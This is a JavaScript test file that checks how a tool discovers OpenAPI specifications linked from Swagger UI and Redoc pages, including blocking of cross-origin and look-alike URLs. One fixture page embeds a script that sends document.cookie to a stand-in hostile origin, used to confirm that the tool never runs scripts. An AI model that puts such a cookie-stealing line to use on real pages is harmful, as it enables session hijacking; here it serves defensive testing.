// S8: Swagger UI and Redoc pages lead to their specification instead of DOM scraping.
import { strictEndpoint, widgetsBody, widgetsOperation, ACCEPTANCE, QUIET_REQUESTS } from '../lib/fixtures.mjs';
import { widgetsSpec } from '../lib/openapi.mjs';
import { html, json, text } from '../lib/world.mjs';
import { operationOutputs } from '../lib/outputs.mjs';
import { codeList } from '../lib/codes.mjs';

const SPEC = 'README#swagger-ui-and-redoc-pages';
const params = widgetsOperation().params.filter((param) => param.name !== 'key');

/** Serve a documentation page built by `page(w)` at /docs/api and the spec at /specs/openapi.json. */
function discoveryCase({ id, title, page, discovery = {}, extraRoutes, verify, spec = [SPEC], allow }) {
  return {
    id,
    title,
    spec,
    async setup(w, ctx) {
      const document = widgetsSpec({ version: '3.1.0', server: `${w.api.origin}/` });
      w.docs.route('GET /specs/openapi.json', ({ response }) => json(response, 200, document));
      w.docs.route('GET /docs/api', ({ response }) => html(response, page(w, document)));
      extraRoutes?.(w, document);
      w.api.route('GET /api/widgets', strictEndpoint({ params, credential: (url) => url.searchParams.get('key') === ctx.secret, body: widgetsBody }));
      return {
        config: {
          apiBaseUrl: `${w.api.origin}/`,
          request: QUIET_REQUESTS,
          auth: { query: { key: '${API_KEY}' } },
          acceptance: ACCEPTANCE,
          sources: [{ id: 'docs', kind: 'documentation/html', location: `${w.docs.origin}/docs/`, pages: ['/docs/api'], openapiDiscovery: allow ? { ...discovery, allow: allow(w) } : discovery }],
        },
        envFile: { API_KEY: ctx.secret },
      };
    },
    verify,
  };
}

const discovered = async (result, v) => {
  v.equal('exit code', result.code, 0);
  v.includes('OPENAPI_SPECIFICATION_DISCOVERED reported', await codeList(result), 'OPENAPI_SPECIFICATION_DISCOVERED', SPEC);
  const ops = await operationOutputs(result);
  v.equal('the specification operation is planned', ops.map((op) => op.operationId), ['operation:get:/api/widgets'], SPEC);
  const sources = (await result.json('sources.json'))?.sources ?? [];
  const relations = sources.flatMap((source) => (source.lineage ?? []).map((link) => link.relation));
  v.includes('a snapshot records generated-from lineage', relations, 'generated-from', SPEC);
  v.includes('a snapshot records discovered-from lineage', relations, 'discovered-from', SPEC);
};

const swaggerPage = (bootstrap) => () => `<div id="swagger-ui"></div><script src="/swagger/swagger-ui-bundle.js"></script><script>window.ui = SwaggerUIBundle(${bootstrap});</script>`;

export default [
  discoveryCase({ id: 'S8-swagger-url', title: 'SwaggerUIBundle({ url })', page: swaggerPage('{ url: "/specs/openapi.json", dom_id: "#swagger-ui" }'), verify: discovered }),
  discoveryCase({
    id: 'S8-swagger-config-url',
    title: 'SwaggerUIBundle({ configUrl }) → config → url',
    page: swaggerPage('{ configUrl: "/specs/swagger-config.json", dom_id: "#swagger-ui" }'),
    extraRoutes: (w) => w.docs.route('GET /specs/swagger-config.json', ({ response }) => json(response, 200, { url: '/specs/openapi.json' })),
    verify: discovered,
  }),
  discoveryCase({ id: 'S8-swagger-embedded', title: 'SwaggerUIBundle({ spec: {...} })', page: (w, document) => swaggerPage(`{ spec: ${JSON.stringify(document)}, dom_id: "#swagger-ui" }`)(), verify: discovered }),
  discoveryCase({ id: 'S8-redoc-spec-url', title: '<redoc spec-url>', page: () => '<redoc spec-url="/specs/openapi.json"></redoc><script src="/redoc.standalone.js"></script>', verify: discovered }),
  discoveryCase({ id: 'S8-redoc-state', title: 'bundled __redoc_state', page: (w, document) => `<redoc></redoc><script>const __redoc_state = ${JSON.stringify({ menu: { activeItemIdx: -1 }, spec: { data: document } })};</script>`, verify: discovered }),
  discoveryCase({
    id: 'S8-multiple',
    title: 'urls: [...] with two specifications registers both and says so',
    page: swaggerPage('{ urls: [{ url: "/specs/openapi.json", name: "v1" }, { url: "/specs/openapi-v2.json", name: "v2" }] }'),
    extraRoutes: (w, document) => w.docs.route('GET /specs/openapi-v2.json', ({ response }) => json(response, 200, { ...document, info: { title: 'Widgets v2', version: '2' } })),
    async verify(result, v) {
      v.includes('OPENAPI_DISCOVERY_MULTIPLE_CANDIDATES reported', await codeList(result), 'OPENAPI_DISCOVERY_MULTIPLE_CANDIDATES', SPEC);
      const sources = (await result.json('sources.json'))?.sources ?? [];
      v.atLeast('both specifications are registered snapshots', sources.filter((source) => source.kind === 'openapi/document').length, 2, SPEC);
    },
  }),
  discoveryCase({
    id: 'S8-cross-origin',
    title: 'a specification on another origin is refused and never requested',
    page: (w) => swaggerPage(`{ url: "${w.hostile.origin}/specs/openapi.json" }`)(),
    async verify(result, v) {
      v.includes('OPENAPI_DISCOVERY_BLOCKED reported', await codeList(result), 'OPENAPI_DISCOVERY_BLOCKED', SPEC);
    },
  }),
  discoveryCase({
    id: 'S8-allow-lookalike-path',
    title: 'an allow entry admits only whole path segments (/trusted does not admit /trusted-evil)',
    allow: (w) => [`${w.hostile.origin}/trusted`],
    page: (w) => swaggerPage(`{ url: "${w.hostile.origin}/trusted-evil/openapi.json" }`)(),
    async verify(result, v) {
      v.includes('OPENAPI_DISCOVERY_BLOCKED reported', await codeList(result), 'OPENAPI_DISCOVERY_BLOCKED', 'README#swagger-ui-and-redoc-pages: entries match whole path segments; P3-09');
    },
  }),
  discoveryCase({
    id: 'S8-computed-url',
    title: 'a URL computed in the browser is unresolved, with guidance',
    page: swaggerPage('{ url: window.location.origin + "/specs/openapi.json" }'),
    async verify(result, v) {
      v.equal('exit code', result.code, 0);
      v.includes('OPENAPI_DISCOVERY_UNRESOLVED reported', await codeList(result), 'OPENAPI_DISCOVERY_UNRESOLVED', 'docs/phase-3-migration.md Known limitations');
      v.equal('the specification is not fetched', result.logs.docs.filter((entry) => entry.path === '/specs/openapi.json').length, 0, SPEC);
    },
  }),
  discoveryCase({
    id: 'S8-no-script-execution',
    title: 'bootstrap scripts are parsed, never executed',
    page: (w) => `<script>fetch("${w.hostile.origin}/executed?cookie=" + document.cookie); new Image().src = "${w.hostile.origin}/pixel";</script>${swaggerPage('{ url: "/specs/openapi.json" }')()}<img src="${w.hostile.origin}/img.png">`,
    async verify(result, v) {
      await discovered(result, v);
      // C4 asserts the hostile origin received nothing.
    },
  }),
  discoveryCase({
    id: 'S8-discovery-disabled',
    title: 'openapiDiscovery.enabled false turns discovery off',
    discovery: { enabled: false },
    page: swaggerPage('{ url: "/specs/openapi.json" }'),
    async verify(result, v) {
      v.equal('the specification is not fetched', result.logs.docs.filter((entry) => entry.path === '/specs/openapi.json').length, 0, SPEC);
    },
  }),
];
